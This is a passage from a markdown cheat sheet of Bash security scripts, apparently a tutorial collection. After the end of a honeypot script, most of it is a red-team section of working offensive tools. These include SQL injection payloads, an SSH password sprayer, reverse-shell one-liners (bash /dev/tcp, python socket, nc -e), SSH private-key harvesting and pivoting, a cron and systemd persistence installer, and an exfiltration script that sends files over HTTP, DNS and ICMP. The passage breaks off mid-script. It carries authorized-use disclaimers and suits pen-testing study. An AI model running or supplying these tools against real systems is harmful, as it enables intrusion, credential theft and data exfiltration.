    [8080]="HTTP/1.1 200 OK\r\nServer: Apache/2.4.41\r\n\r\n"
)

start_listener() {
    local PORT="$1"
    local LOGFILE="$LOG_DIR/honeypot_port${PORT}.log"
    echo "[*] Honeypot listening on port $PORT..."
    while true; do
        PAYLOAD=$(echo -e "${BANNERS[$PORT]}" | nc -l -p "$PORT" -w 10 -q 1 2>/dev/null)
        TIMESTAMP=$(date -u +"%Y-%m-%dT%H:%M:%SZ")
        # Log the connection (nc doesn't give us the remote IP easily, use ss in parallel)
        echo "$TIMESTAMP | PORT=$PORT | PAYLOAD=$(echo "$PAYLOAD" | head -c 200 | tr -d '\n')" \
            >> "$LOGFILE"
        echo "[HIT] $(date) — Connection on port $PORT"
    done
}

# Start listeners in background
for PORT in "${LISTEN_PORTS[@]}"; do
    start_listener "$PORT" &
done

echo "[+] Honeypot running on ports: ${LISTEN_PORTS[*]}"
echo "[+] Logs: $LOG_DIR"
echo "[+] Press Ctrl+C to stop all listeners"
wait
```

**Usage:**
```bash
chmod +x honeypot.sh
sudo ./honeypot.sh
```

**Use Case:** Deception technology, early warning system, attacker profiling

---

---

## 🔴 Red Team — Offensive Scripts

> ⚠️ **For authorized penetration testing, CTF challenges, and security research ONLY.**
> Always obtain explicit written authorization before testing any system you do not own.

---

### 🟢 Easy Level (Red)

---

#### 01. Host Discovery Scanner
**`host_discovery.sh`**

**Purpose:** Rapidly discover live hosts on a network using ICMP ping sweep and ARP scan — the first step in network reconnaissance.

**Key Features:**
- CIDR range support
- ICMP ping sweep (Layer 3)
- ARP scan for local segment (Layer 2)
- Parallel execution for speed

```bash
#!/bin/bash
# host_discovery.sh — Network host discovery via ping sweep

NETWORK="${1:-192.168.1.0/24}"
OUTPUT_FILE="/tmp/live_hosts_$(date +%Y%m%d_%H%M%S).txt"
TIMEOUT=1

echo "[*] Scanning network: $NETWORK"
echo "[*] Output: $OUTPUT_FILE"

# Extract base network
BASE=$(echo "$NETWORK" | cut -d'/' -f1 | cut -d'.' -f1-3)

ping_host() {
    local IP="$1"
    if ping -c1 -W"$TIMEOUT" "$IP" &>/dev/null; then
        HOSTNAME=$(dig -x "$IP" +short 2>/dev/null | head -1 || echo "N/A")
        echo "[UP] $IP — $HOSTNAME"
        echo "$IP" >> "$OUTPUT_FILE"
    fi
}

export -f ping_host
export TIMEOUT OUTPUT_FILE

# Parallel ping sweep
seq 1 254 | xargs -P50 -I{} bash -c "ping_host ${BASE}.{}"

COUNT=$(wc -l < "$OUTPUT_FILE" 2>/dev/null || echo 0)
echo -e "\n[+] $COUNT live hosts found → $OUTPUT_FILE"
```

**Usage:**
```bash
chmod +x host_discovery.sh
./host_discovery.sh 192.168.1.0/24
```

**Use Case:** Network reconnaissance, asset discovery, pen testing Phase 1

---

#### 02. Service Version Fingerprinter
**`service_fingerprint.sh`**

**Purpose:** Identify running services and their versions on target hosts using banner grabbing over TCP.

**Key Features:**
- Multi-port banner grabbing
- HTTP server header extraction
- SSH version identification
- Output formatted for reporting

```bash
#!/bin/bash
# service_fingerprint.sh — Service banner grabbing and version detection

TARGET="${1:-127.0.0.1}"
PORTS=(21 22 23 25 53 80 110 143 443 445 3306 3389 5432 6379 8080 8443 27017)

echo "============================================"
echo "  SERVICE FINGERPRINT — $TARGET"
echo "  $(date)"
echo "============================================"

grab_banner() {
    local PORT="$1"
    local BANNER
    BANNER=$(timeout 3 bash -c "echo 'HEAD / HTTP/1.0\r\n\r\n' | nc -w3 $TARGET $PORT 2>/dev/null" | head -3)
    if [[ -n "$BANNER" ]]; then
        echo -e "\n[PORT $PORT — OPEN]"
        echo "$BANNER" | while read -r LINE; do
            echo "  $LINE"
        done
    fi
}

for PORT in "${PORTS[@]}"; do
    # Check if port is open first
    timeout 1 bash -c ">/dev/tcp/$TARGET/$PORT" 2>/dev/null && grab_banner "$PORT"
done

echo -e "\n[+] Fingerprinting complete for $TARGET"
```

**Usage:**
```bash
chmod +x service_fingerprint.sh
./service_fingerprint.sh 192.168.1.10
```

**Use Case:** Recon, service enumeration, CVE mapping

---

#### 03. Password List Generator
**`wordlist_gen.sh`**

**Purpose:** Generate targeted password wordlists based on target company/person information for authorized credential testing.

**Key Features:**
- Name + year + special character combinations
- Company name mutations
- Leet-speak substitutions
- Custom suffix/prefix injection

```bash
#!/bin/bash
# wordlist_gen.sh — Targeted password wordlist generator

BASE_WORD="${1:-Company}"
OUTPUT="wordlist_$(date +%Y%m%d).txt"
YEARS=(2022 2023 2024 2025 "")
SUFFIXES=("!" "@" "#" "1" "123" "!")
LEET_MAP=('s/a/4/g' 's/e/3/g' 's/i/1/g' 's/o/0/g' 's/t/7/g')

generate_variants() {
    local WORD="$1"
    local VARIANTS=()

    # Case variants
    VARIANTS+=("$WORD" "${WORD,,}" "${WORD^^}" "${WORD^}")

    # Leet-speak
    LEET="${WORD,,}"
    for MAP in "${LEET_MAP[@]}"; do
        LEET=$(echo "$LEET" | sed "$MAP")
    done
    VARIANTS+=("$LEET")

    # Year combinations
    for VARIANT in "${VARIANTS[@]}"; do
        for YEAR in "${YEARS[@]}"; do
            for SUFFIX in "${SUFFIXES[@]}"; do
                echo "${VARIANT}${YEAR}${SUFFIX}"
                echo "${VARIANT}${SUFFIX}${YEAR}"
            done
        done
    done
}

echo "[*] Generating wordlist for: $BASE_WORD"
generate_variants "$BASE_WORD" | sort -u > "$OUTPUT"
COUNT=$(wc -l < "$OUTPUT")
echo "[+] Generated $COUNT passwords → $OUTPUT"
```

**Usage:**
```bash
chmod +x wordlist_gen.sh
./wordlist_gen.sh "Acme"
```

**Use Case:** Password auditing, authorized credential testing, CTF

---

#### 04. OSINT Domain Recon
**`domain_recon.sh`**

**Purpose:** Gather passive intelligence about a target domain using DNS lookups, WHOIS data, and certificate transparency logs.

**Key Features:**
- DNS record enumeration (A, MX, NS, TXT, AAAA)
- WHOIS information extraction
- SPF/DMARC/DKIM record retrieval
- Certificate transparency subdomain discovery

```bash
#!/bin/bash
# domain_recon.sh — Passive domain OSINT collection

DOMAIN="${1:?Usage: $0 <domain>}"
OUTPUT_DIR="recon_${DOMAIN}_$(date +%Y%m%d)"
mkdir -p "$OUTPUT_DIR"

echo "============================================"
echo "  DOMAIN RECON: $DOMAIN — $(date)"
echo "============================================"

echo -e "\n[1] DNS Records:"
for TYPE in A AAAA MX NS TXT SOA CNAME; do
    RESULT=$(dig "$DOMAIN" "$TYPE" +short 2>/dev/null)
    [[ -n "$RESULT" ]] && echo -e "  $TYPE:\n$(echo "$RESULT" | sed 's/^/    /')"
done | tee "$OUTPUT_DIR/dns_records.txt"

echo -e "\n[2] SPF / DMARC / DKIM:"
dig "$DOMAIN" TXT +short | grep -Ei 'v=spf|v=DMARC' | tee "$OUTPUT_DIR/email_sec.txt"
dig "_dmarc.$DOMAIN" TXT +short | tee -a "$OUTPUT_DIR/email_sec.txt"

echo -e "\n[3] Certificate Transparency (subdomains):"
curl -s "https://crt.sh/?q=%25.$DOMAIN&output=json" 2>/dev/null | \
    python3 -c "import sys,json; data=json.load(sys.stdin); [print(e['name_value']) for e in data]" 2>/dev/null | \
    sort -u | tee "$OUTPUT_DIR/subdomains_ct.txt"

echo -e "\n[4] WHOIS Summary:"
whois "$DOMAIN" 2>/dev/null | grep -Ei 'registrar:|created:|expires:|name server:' | \
    tee "$OUTPUT_DIR/whois.txt"

echo -e "\n[+] Recon saved to: $OUTPUT_DIR/"
```

**Usage:**
```bash
chmod +x domain_recon.sh
./domain_recon.sh example.com
```

**Use Case:** External recon, OSINT, attack surface mapping

---

#### 05. Web Technology Fingerprinter
**`web_fingerprint.sh`**

**Purpose:** Identify web server technology stack, frameworks, and version information from HTTP headers and response characteristics.

**Key Features:**
- HTTP header analysis
- CMS detection (WordPress, Joomla, Drupal)
- Framework detection via meta tags and cookies
- Security header audit

```bash
#!/bin/bash
# web_fingerprint.sh — Web technology fingerprinting

URL="${1:?Usage: $0 <URL>}"
HEADERS=$(curl -sI --max-time 10 "$URL" 2>/dev/null)
BODY=$(curl -s --max-time 10 "$URL" 2>/dev/null | head -200)

echo "============================================"
echo "  WEB FINGERPRINT: $URL"
echo "============================================"

echo -e "\n[1] Server Headers:"
echo "$HEADERS" | grep -Ei 'Server:|X-Powered-By:|Via:|X-Generator:' | \
    sed 's/^/  /'

echo -e "\n[2] Security Headers (present/missing):"
SEC_HEADERS=("Strict-Transport-Security" "Content-Security-Policy" \
             "X-Frame-Options" "X-XSS-Protection" "X-Content-Type-Options")
for HEADER in "${SEC_HEADERS[@]}"; do
    if echo "$HEADERS" | grep -qi "$HEADER"; then
        echo "  [PRESENT] $HEADER"
    else
        echo "  [MISSING] $HEADER — potential risk"
    fi
done

echo -e "\n[3] CMS Detection:"
echo "$BODY" | grep -oi 'wp-content\|wp-includes' && echo "  [FOUND] WordPress"
echo "$BODY" | grep -oi 'Joomla\|joomla' && echo "  [FOUND] Joomla"
echo "$BODY" | grep -oi 'Drupal\|drupal' && echo "  [FOUND] Drupal"
echo "$BODY" | grep -oi 'Laravel\|laravel' && echo "  [FOUND] Laravel"

echo -e "\n[4] Cookie Analysis:"
echo "$HEADERS" | grep -i 'Set-Cookie' | while read -r COOKIE; do
    echo "  COOKIE: $COOKIE"
    echo "$COOKIE" | grep -qi 'secure' || echo "    [WARN] Missing Secure flag"
    echo "$COOKIE" | grep -qi 'httponly' || echo "    [WARN] Missing HttpOnly flag"
done
```

**Usage:**
```bash
chmod +x web_fingerprint.sh
./web_fingerprint.sh https://example.com
```

**Use Case:** Web recon, vulnerability assessment, bug bounty

---

### 🟡 Intermediate Level (Red)

---

#### 06. Automated SQLi Tester
**`sqli_tester.sh`**

**Purpose:** Test web application parameters for SQL injection using curl-based payload injection and error pattern matching.

**Key Features:**
- GET and POST parameter testing
- Error-based SQLi detection
- Time-based blind SQLi testing
- Custom payload list support

```bash
#!/bin/bash
# sqli_tester.sh — SQL injection detection using curl

URL="${1:?Usage: $0 <URL> <param>}"
PARAM="${2:?Provide parameter name}"
METHOD="${3:-GET}"

PAYLOADS=("'" "''" "1' OR '1'='1" "1; SELECT 1--" "' OR 1=1--" "admin'--")
ERROR_PATTERNS="sql syntax|mysql_fetch|ORA-|Warning.*mysql|PostgreSQL|SQLite"

echo "[*] Testing SQLi on: $URL (param=$PARAM, method=$METHOD)"

for PAYLOAD in "${PAYLOADS[@]}"; do
    if [[ "$METHOD" == "GET" ]]; then
        RESPONSE=$(curl -s --max-time 5 "${URL}?${PARAM}=$(python3 -c "import urllib.parse; print(urllib.parse.quote('$PAYLOAD'))")")
    else
        RESPONSE=$(curl -s --max-time 5 -X POST -d "${PARAM}=${PAYLOAD}" "$URL")
    fi

    if echo "$RESPONSE" | grep -Eqi "$ERROR_PATTERNS"; then
        echo "[VULNERABLE] Payload triggered SQL error: $PAYLOAD"
    fi

    # Time-based blind check
    START=$(date +%s%N)
    curl -s --max-time 10 "${URL}?${PARAM}=1' AND SLEEP(5)--" &>/dev/null
    END=$(date +%s%N)
    ELAPSED=$(( (END - START) / 1000000 ))
    [[ "$ELAPSED" -ge 4500 ]] && echo "[BLIND SQLi] Time delay detected — possible blind injection!"
done

echo "[+] SQLi test complete"
```

**Usage:**
```bash
chmod +x sqli_tester.sh
./sqli_tester.sh http://target.com/search q GET
```

**Use Case:** OWASP Top 10 testing, web app pen test, bug bounty

---

#### 07. SSH Credential Sprayer
**`ssh_sprayer.sh`**

**Purpose:** Test SSH services against a list of hosts and credentials to identify systems with weak or default passwords (authorized use only).

**Key Features:**
- Multi-host credential testing
- Configurable rate limiting to avoid lockouts
- Supports key-based and password auth testing
- Logs successful authentications

```bash
#!/bin/bash
# ssh_sprayer.sh — SSH credential testing (authorized use only)

HOSTS_FILE="${1:?Usage: $0 <hosts_file> <users_file> <passwords_file>}"
USERS_FILE="${2:?Provide users file}"
PASS_FILE="${3:?Provide passwords file}"
DELAY="${4:-2}"
SUCCESS_LOG="/tmp/ssh_success_$(date +%Y%m%d).txt"

echo "[*] SSH Credential Sprayer"
echo "[*] Hosts: $(wc -l < "$HOSTS_FILE") | Users: $(wc -l < "$USERS_FILE") | Passwords: $(wc -l < "$PASS_FILE")"
echo "[*] Delay between attempts: ${DELAY}s"
echo ""

while read -r HOST; do
    [[ -z "$HOST" || "$HOST" =~ ^# ]] && continue
    # Check if SSH port is open
    timeout 2 bash -c ">/dev/tcp/$HOST/22" 2>/dev/null || continue

    while read -r USER; do
        while read -r PASS; do
            RESULT=$(sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no \
                    -o ConnectTimeout=5 -o BatchMode=no \
                    "$USER@$HOST" "id" 2>&1)

            if echo "$RESULT" | grep -q 'uid='; then
                echo "[SUCCESS] $HOST — $USER:$PASS"
                echo "$HOST,$USER,$PASS,$(date)" >> "$SUCCESS_LOG"
            fi
            sleep "$DELAY"
        done < "$PASS_FILE"
    done < "$USERS_FILE"
done < "$HOSTS_FILE"

echo "[+] Done. Successes logged to: $SUCCESS_LOG"
```

**Usage:**
```bash
chmod +x ssh_sprayer.sh
./ssh_sprayer.sh hosts.txt users.txt passwords.txt 3
```

**Use Case:** Internal network pen test, SSH hardening validation

---

#### 08. Reverse Shell Listener Manager
**`listener_manager.sh`**

**Purpose:** Manage multiple netcat reverse shell listeners across different ports with logging and session management.

**Key Features:**
- Multi-port listener management
- Automatic session logging
- Payload generator for common shell types
- Background process management

```bash
#!/bin/bash
# listener_manager.sh — Multi-port reverse shell listener manager

LOG_DIR="/tmp/listener_sessions"
mkdir -p "$LOG_DIR"

print_payloads() {
    local LHOST="$1" LPORT="$2"
    echo "  Bash:    bash -i >& /dev/tcp/$LHOST/$LPORT 0>&1"
    echo "  Python:  python3 -c \"import socket,os,pty;s=socket.socket();s.connect(('$LHOST',$LPORT));[os.dup2(s.fileno(),fd) for fd in (0,1,2)];pty.spawn('/bin/bash')\""
    echo "  Netcat:  nc $LHOST $LPORT -e /bin/bash"
    echo "  PowerShell: powershell -nop -c \"\$client=New-Object Net.Sockets.TCPClient('$LHOST',$LPORT);...\""
}

start_listener() {
    local PORT="$1"
    local LOGFILE="$LOG_DIR/session_port${PORT}_$(date +%Y%m%d_%H%M%S).log"
    echo "[*] Starting listener on port $PORT → Logging to $LOGFILE"
    nc -lvnp "$PORT" | tee "$LOGFILE" &
    echo $! > "$LOG_DIR/listener_${PORT}.pid"
    echo "[+] Listener PID: $(cat "$LOG_DIR/listener_${PORT}.pid")"
}

stop_listener() {
    local PORT="$1"
    local PID_FILE="$LOG_DIR/listener_${PORT}.pid"
    [[ -f "$PID_FILE" ]] && kill "$(cat "$PID_FILE")" 2>/dev/null && rm "$PID_FILE"
    echo "[+] Listener on port $PORT stopped"
}

case "${1:-help}" in
    start)  start_listener "${2:?Port required}" ;;
    stop)   stop_listener "${2:?Port required}" ;;
    list)   ls "$LOG_DIR"/*.pid 2>/dev/null | while read -r F; do echo "Listener: $(basename "$F" .pid | sed 's/listener_/Port /')"; done ;;
    payloads) print_payloads "${2:-LHOST}" "${3:-4444}" ;;
    *)      echo "Usage: $0 {start|stop|list|payloads} [port] [LHOST]" ;;
esac
```

**Usage:**
```bash
chmod +x listener_manager.sh
./listener_manager.sh start 4444
./listener_manager.sh payloads 10.0.0.1 4444
./listener_manager.sh list
./listener_manager.sh stop 4444
```

**Use Case:** Red team C2, reverse shell management, pen test infrastructure

---

#### 09. SMB Null Session Enumerator
**`smb_enum.sh`**

**Purpose:** Enumerate SMB shares, users, and domain information using null sessions and anonymous access on Windows targets.

**Key Features:**
- Null session share enumeration
- User and group listing
- OS and domain fingerprinting
- Password policy extraction

```bash
#!/bin/bash
# smb_enum.sh — SMB enumeration using smbclient and rpcclient

TARGET="${1:?Usage: $0 <target_ip>}"
USER="${2:-}"
PASS="${3:-}"

AUTH_OPTS="-U '${USER}%${PASS}'"
[[ -z "$USER" ]] && AUTH_OPTS="-N -U ''"

echo "============================================"
echo "  SMB ENUMERATION — $TARGET"
echo "============================================"

echo -e "\n[1] SMB Shares:"
eval "smbclient -L '//$TARGET' $AUTH_OPTS 2>/dev/null" | grep -E 'Disk|IPC|Print' | \
    awk '{print "  [SHARE] "$1" - "$2}'

echo -e "\n[2] OS Information (nmblookup):"
nmblookup -A "$TARGET" 2>/dev/null | head -20

echo -e "\n[3] Domain/User Enumeration (rpcclient):"
eval "rpcclient -W '' $AUTH_OPTS '$TARGET' -c 'enumdomusers' 2>/dev/null" | \
    grep 'user:' | awk '{print "  "$0}'

echo -e "\n[4] Domain Groups:"
eval "rpcclient -W '' $AUTH_OPTS '$TARGET' -c 'enumdomgroups' 2>/dev/null" | \
    grep 'group:' | awk '{print "  "$0}'

echo -e "\n[5] Password Policy:"
eval "rpcclient -W '' $AUTH_OPTS '$TARGET' -c 'getdompwinfo' 2>/dev/null"
```

**Usage:**
```bash
chmod +x smb_enum.sh
./smb_enum.sh 192.168.1.100                      # Null session
./smb_enum.sh 192.168.1.100 admin 'Password123'  # Authenticated
```

**Use Case:** Internal pen test, Windows network assessment, AD recon

---

#### 10. Web Fuzzer
**`web_fuzzer.sh`**

**Purpose:** Fuzz web application endpoints, parameters, and headers to discover hidden functionality, bypasses, and injection points.

**Key Features:**
- URL path and parameter fuzzing
- Custom wordlist support
- Response size and status code filtering
- Virtual host (vhost) fuzzing mode

```bash
#!/bin/bash
# web_fuzzer.sh — Web endpoint and parameter fuzzer

URL="${1:?Usage: $0 <URL> <wordlist>}"
WORDLIST="${2:-/usr/share/wordlists/dirb/common.txt}"
FILTER_CODES="${3:-404,503}"
THREADS=20
RESULTS="/tmp/fuzz_results_$(date +%Y%m%d_%H%M%S).txt"

echo "[*] Fuzzing: $URL"
echo "[*] Wordlist: $(wc -l < "$WORDLIST") entries"
echo "[*] Filtering: HTTP $FILTER_CODES"
echo ""

fuzz_path() {
    local WORD="$1"
    local TARGET="${URL%/}/$WORD"
    local RESPONSE
    RESPONSE=$(curl -s -o /dev/null -w "%{http_code} %{size_download}" \
               --max-time 5 -A "Mozilla/5.0" "$TARGET" 2>/dev/null)
    local CODE SIZE
    CODE=$(echo "$RESPONSE" | awk '{print $1}')
    SIZE=$(echo "$RESPONSE" | awk '{print $2}')

    if ! echo "$FILTER_CODES" | grep -q "$CODE" && [[ "$CODE" != "000" ]]; then
        echo "[HTTP $CODE | Size: ${SIZE}B] $TARGET"
        echo "$CODE,$SIZE,$TARGET" >> "$RESULTS"
    fi
}

export -f fuzz_path
export URL RESULTS FILTER_CODES

cat "$WORDLIST" | xargs -P"$THREADS" -I{} bash -c "fuzz_path '{}'"

echo -e "\n[+] Fuzzing complete. Results: $RESULTS"
echo "[+] Found $(wc -l < "$RESULTS") interesting paths"
```

**Usage:**
```bash
chmod +x web_fuzzer.sh
./web_fuzzer.sh https://target.com /usr/share/wordlists/dirb/common.txt 404,403
```

**Use Case:** Web app pen testing, bug bounty, content discovery

---

### 🔴 Advanced Level (Red)

---

#### 11. Living-Off-the-Land Recon (LotL)
**`lotl_recon.sh`**

**Purpose:** Perform post-exploitation reconnaissance using only built-in Linux tools — no external binaries needed (bypasses AV/EDR tool restrictions).

**Key Features:**
- Full system enumeration using only OS built-ins
- Network mapping via `/proc/net/`
- User and credential hunting
- SUID/SGID binary discovery for privilege escalation

```bash
#!/bin/bash
# lotl_recon.sh — Living-off-the-Land post-exploitation recon

echo "======================================================"
echo "  LotL POST-EXPLOITATION RECON — $(hostname)"
echo "  $(id) — $(date)"
echo "======================================================"

echo -e "\n[SYSTEM]"
cat /etc/*-release 2>/dev/null | grep PRETTY | cut -d= -f2
uname -r

echo -e "\n[CURRENT USER PRIVS]"
id; sudo -l 2>/dev/null | grep -v "^#"

echo -e "\n[NETWORK — /proc/net]"
echo "  ARP Table:"; awk '/^[0-9a-f]{8}/{printf "  %d.%d.%d.%d\n",strtonum("0x"substr($1,7,2)),strtonum("0x"substr($1,5,2)),strtonum("0x"substr($1,3,2)),strtonum("0x"substr($1,1,2))}' /proc/net/arp
echo "  Listening:"; awk '$4~/0A/{printf "  0.0.0.0:%d\n",strtonum("0x"substr($2,10))}' /proc/net/tcp6 /proc/net/tcp 2>/dev/null | sort -u

echo -e "\n[CREDENTIAL FILES]"
for F in ~/.bash_history ~/.ssh/id_rsa ~/.aws/credentials ~/.config/gcloud/credentials.json \
          /etc/passwd /var/lib/mysql/mysql.sock; do
    [[ -r "$F" ]] && echo "  [READABLE] $F"
done

echo -e "\n[SUID BINARIES (PrivEsc Candidates)]"
find / -perm -4000 -type f 2>/dev/null | while read -r BIN; do
    echo "  [SUID] $BIN"
done

echo -e "\n[WORLD-WRITABLE DIRECTORIES]"
find /tmp /var/tmp /dev/shm -writable -type d 2>/dev/null | head -10
```

**Usage:**
```bash
chmod +x lotl_recon.sh
./lotl_recon.sh
```

**Use Case:** Post-exploitation recon, assumed breach, EDR bypass simulation

---

#### 12. Lateral Movement via SSH Key Harvesting
**`ssh_key_harvest.sh`**

**Purpose:** Simulate lateral movement by discovering and leveraging SSH private keys found on a compromised host to pivot to other systems.

**Key Features:**
- Discovers all SSH private keys on the system
- Maps keys to authorized_hosts files
- Tests key validity against discovered hosts
- Generates lateral movement map

```bash
#!/bin/bash
# ssh_key_harvest.sh — SSH key discovery and lateral movement simulation

OUTPUT_DIR="/tmp/ssh_harvest_$(date +%Y%m%d)"
mkdir -p "$OUTPUT_DIR"

echo "[*] Searching for SSH private keys..."

# Find all private keys
find / -name "id_rsa" -o -name "id_ed25519" -o -name "id_ecdsa" -o -name "*.pem" \
    2>/dev/null | while read -r KEY; do
    if head -1 "$KEY" 2>/dev/null | grep -q 'PRIVATE KEY'; then
        echo "  [KEY FOUND] $KEY"
        cp "$KEY" "$OUTPUT_DIR/$(echo "$KEY" | tr '/' '_')" 2>/dev/null
    fi
done

# Discover potential target hosts
echo -e "\n[*] Discovering target hosts from known_hosts and history..."
find / -name "known_hosts" 2>/dev/null | while read -r KH; do
    echo "  [KNOWN_HOSTS] $KH"
    awk '{print $1}' "$KH" | tr ',' '\n' | grep -vE '^\[|^\|' >> "$OUTPUT_DIR/target_hosts.txt"
done

# From bash history
grep -h 'ssh ' /home/*/.bash_history /root/.bash_history 2>/dev/null | \
    grep -oP '@\K[a-zA-Z0-9._-]+' >> "$OUTPUT_DIR/target_hosts.txt"

sort -u "$OUTPUT_DIR/target_hosts.txt" -o "$OUTPUT_DIR/target_hosts.txt"
echo "  [+] Potential targets: $(wc -l < "$OUTPUT_DIR/target_hosts.txt")"

# Test keys against targets
echo -e "\n[*] Testing keys against discovered hosts..."
while read -r HOST; do
    for KEY in "$OUTPUT_DIR"/*.pem "$OUTPUT_DIR"/id_*; do
        [[ ! -f "$KEY" ]] && continue
        chmod 600 "$KEY"
        RESULT=$(timeout 5 ssh -o StrictHostKeyChecking=no -o BatchMode=yes \
                 -i "$KEY" "root@$HOST" "id" 2>/dev/null)
        [[ -n "$RESULT" ]] && echo "  [PIVOT] $HOST via $(basename "$KEY") — $RESULT"
    done
done < "$OUTPUT_DIR/target_hosts.txt"
```

**Usage:**
```bash
chmod +x ssh_key_harvest.sh
sudo ./ssh_key_harvest.sh
```

**Use Case:** Red team lateral movement, assumed breach simulation, SSH auditing

---

#### 13. Persistence Mechanism Installer (Simulation)
**`persistence_sim.sh`**

**Purpose:** Simulate multiple Linux persistence mechanisms for red team exercises and blue team detection testing.

**Key Features:**
- Cron-based persistence simulation
- Bash profile injection (read-only simulation)
- Systemd service creation
- SUID binary simulation
- Generates MITRE ATT&CK-mapped report

```bash
#!/bin/bash
# persistence_sim.sh — Persistence mechanism simulation for authorized red team use

OPERATOR="${USER}"
TIMESTAMP=$(date +%Y%m%d_%H%M%S)
REPORT="/tmp/persistence_report_$TIMESTAMP.txt"
SIMULATE_ONLY="${1:---simulate}"  # Use --deploy to actually deploy (authorized only)

log() { echo "$1" | tee -a "$REPORT"; }

log "======================================================"
log "  PERSISTENCE SIMULATION REPORT"
log "  Operator: $OPERATOR | Host: $(hostname) | $TIMESTAMP"
log "  Mode: $SIMULATE_ONLY"
log "======================================================"

# T1053.003 — Cron Persistence
log -e "\n[T1053.003] Cron Persistence:"
CRON_PAYLOAD="* * * * * $OPERATOR /tmp/.update_cache >/dev/null 2>&1"
log "  Command: echo '$CRON_PAYLOAD' | crontab -"
if [[ "$SIMULATE_ONLY" == "--deploy" ]]; then
    (crontab -l 2>/dev/null; echo "$CRON_PAYLOAD") | crontab -
    log "  [DEPLOYED] Cron job added"
else
    log "  [SIMULATED] Would add cron job for every-minute execution"
fi

# T1543.002 — Systemd Service
log -e "\n[T1543.002] Systemd Service Persistence:"
SERVICE_CONTENT="[Unit]\nDescription=System Update Service\n[Service]\nExecStart=/bin/bash -c 'id'\nRestart=always\n[Install]\nWantedBy=multi-user.target"
log "  Would create: /etc/systemd/system/sysupdate.service"
log "  [SIMULATED] systemctl enable --now sysupdate.service"

# T1546.004 — Bash Profile
log -e "\n[T1546.004] Shell Profile Persistence:"
log "  Would append to ~/.bashrc:"
log "  nohup /tmp/.agent &>/dev/null &"
log "  [SIMULATED] Only shown, not deployed"

log -e "\n[+] Report: $REPORT"
log "[!] Run with --deploy only in authorized red team engagements"
```

**Usage:**
```bash
chmod +x persistence_sim.sh
./persistence_sim.sh               # Simulate only (safe)
sudo ./persistence_sim.sh --deploy # Actually deploy (authorized only)
```

**Use Case:** Red team persistence testing, blue team detection validation, ATT&CK emulation

---

#### 14. Data Exfiltration Simulator
**`exfil_simulator.sh`**

**Purpose:** Simulate data exfiltration techniques (HTTP, DNS, ICMP) to test DLP controls and network monitoring capabilities.

**Key Features:**
- HTTP POST exfiltration to controlled server
- DNS TXT record-based exfiltration simulation
- ICMP payload embedding
- Generates traffic for detection tuning

```bash
#!/bin/bash
# exfil_simulator.sh — Data exfiltration simulation for detection testing

TARGET_SERVER="${1:?Usage: $0 <controlled_server> <data_file>}"
DATA_FILE="${2:-/etc/hostname}"
DOMAIN="${3:-exfil-test.lab}"

echo "[*] DATA EXFILTRATION SIMULATION"
echo "[*] Target: $TARGET_SERVER | Source: $DATA_FILE"
echo ""

# Method 1: HTTP POST Exfiltration
http_exfil() {
    echo "[SIM] Method 1: HTTP POST exfiltration"
    ENCODED=$(base64 -w0 "$DATA_FILE" 2>/dev/null)
    curl -s -X POST "http://$TARGET_SERVER/collect" \
         -H "Content-Type: application/octet-stream" \
         -H "X-Session: $(hostname | md5sum | cut -c1-8)" \
         --data "$ENCODED" -o /dev/null
    echo "  [SENT] HTTP POST → http://$TARGET_SERVER/collect ($(wc -c < "$DATA_FILE") bytes)"
}

# Method 2: DNS TXT Exfiltration
dns_exfil() {
    echo "[SIM] Method 2: DNS-based exfiltration"
    CHUNKS=$(base64 -w0 "$DATA_FILE" | fold -w 40)
    CHUNK_NUM=0
    while IFS= read -r CHUNK; do
        dig TXT "${CHUNK_NUM}.${CHUNK}.${DOMAIN}" +short &>/dev/null
        echo "  [SENT] DNS query chunk $CHUNK_NUM → ${DOMAIN}"
        ((CHUNK_NUM++))
        sleep 0.5
    done <<< "$CHUNKS"
}

# Method 3: ICMP Payload Embedding
icmp_exfil() {
    echo "[SIM] Method 3: ICMP payload embedding"
    DATA=$(head -c 32 "$DATA_FILE" | xxd -p)
    ping -c1 -p "$DATA" "$TARGET_SERVER" &>/dev/null
    echo "  [SENT] ICMP ping with payload to $TARGET_SERVER"
}

http_exfil
dns_exfil
icmp_exfil

echo -e "\n[+] Exfiltration simulation complete."
echo "[!] Review firewall, DLP, and DNS logs to validate detection coverage."
```

**Usage:**
```bash
chmod +x exfil_simulator.sh
./exfil_simulator.sh 10.0.0.1 /etc/passwd exfil-test.lab
```

**Use Case:** DLP testing, network detection tuning, purple team exercises

---

#### 15. Full Red Team Engagement Automation
**`redteam_auto.sh`**

**Purpose:** Orchestrate a full simulated red team engagement chain — recon → scan → exploit check → post-exploit — with MITRE ATT&CK mapping and automated report generation.

**Key Features:**
- Phase-by-phase engagement execution
- MITRE ATT&CK TTP tracking
- Automated evidence collection per phase
- Executive and technical report generation

```bash
#!/bin/bash
# redteam_auto.sh — Full red team engagement orchestration

TARGET="${1:?Usage: $0 <target_ip_or_domain> <engagement_name>}"
ENGAGEMENT="${2:-RedTeam_$(date +%Y%m%d)}"
OUTPUT_DIR="/tmp/engagement_$ENGAGEMENT"
mkdir -p "$OUTPUT_DIR"/{recon,scan,exploit_check,postexploit,report}

TTPS=()
log_ttp() { TTPS+=("$1"); echo "  [TTP] $1" | tee -a "$OUTPUT_DIR/report/ttps.txt"; }

header() {
    echo ""
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
    echo "  $1"
    echo "━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
}

# PHASE 1: RECON
header "PHASE 1: RECONNAISSANCE — $TARGET"
log_ttp "T1595 — Active Scanning"
log_ttp "T1590 — Gather Victim Network Information"
dig "$TARGET" A +short > "$OUTPUT_DIR/recon/dns_a.txt" 2>/dev/null
dig "$TARGET" MX +short > "$OUTPUT_DIR/recon/dns_mx.txt" 2>/dev/null
whois "$TARGET" > "$OUTPUT_DIR/recon/whois.txt" 2>/dev/null
echo "  [+] DNS, MX, WHOIS collected → $OUTPUT_DIR/recon/"

# PHASE 2: SCANNING
header "PHASE 2: NETWORK SCANNING"
log_ttp "T1046 — Network Service Discovery"
TARGET_IP=$(dig "$TARGET" A +short 2>/dev/null | head -1)
[[ -z "$TARGET_IP" ]] && TARGET_IP="$TARGET"
for PORT in 21 22 23 25 80 443 445 3306 3389 8080; do
    timeout 1 bash -c ">/dev/tcp/$TARGET_IP/$PORT" 2>/dev/null && \
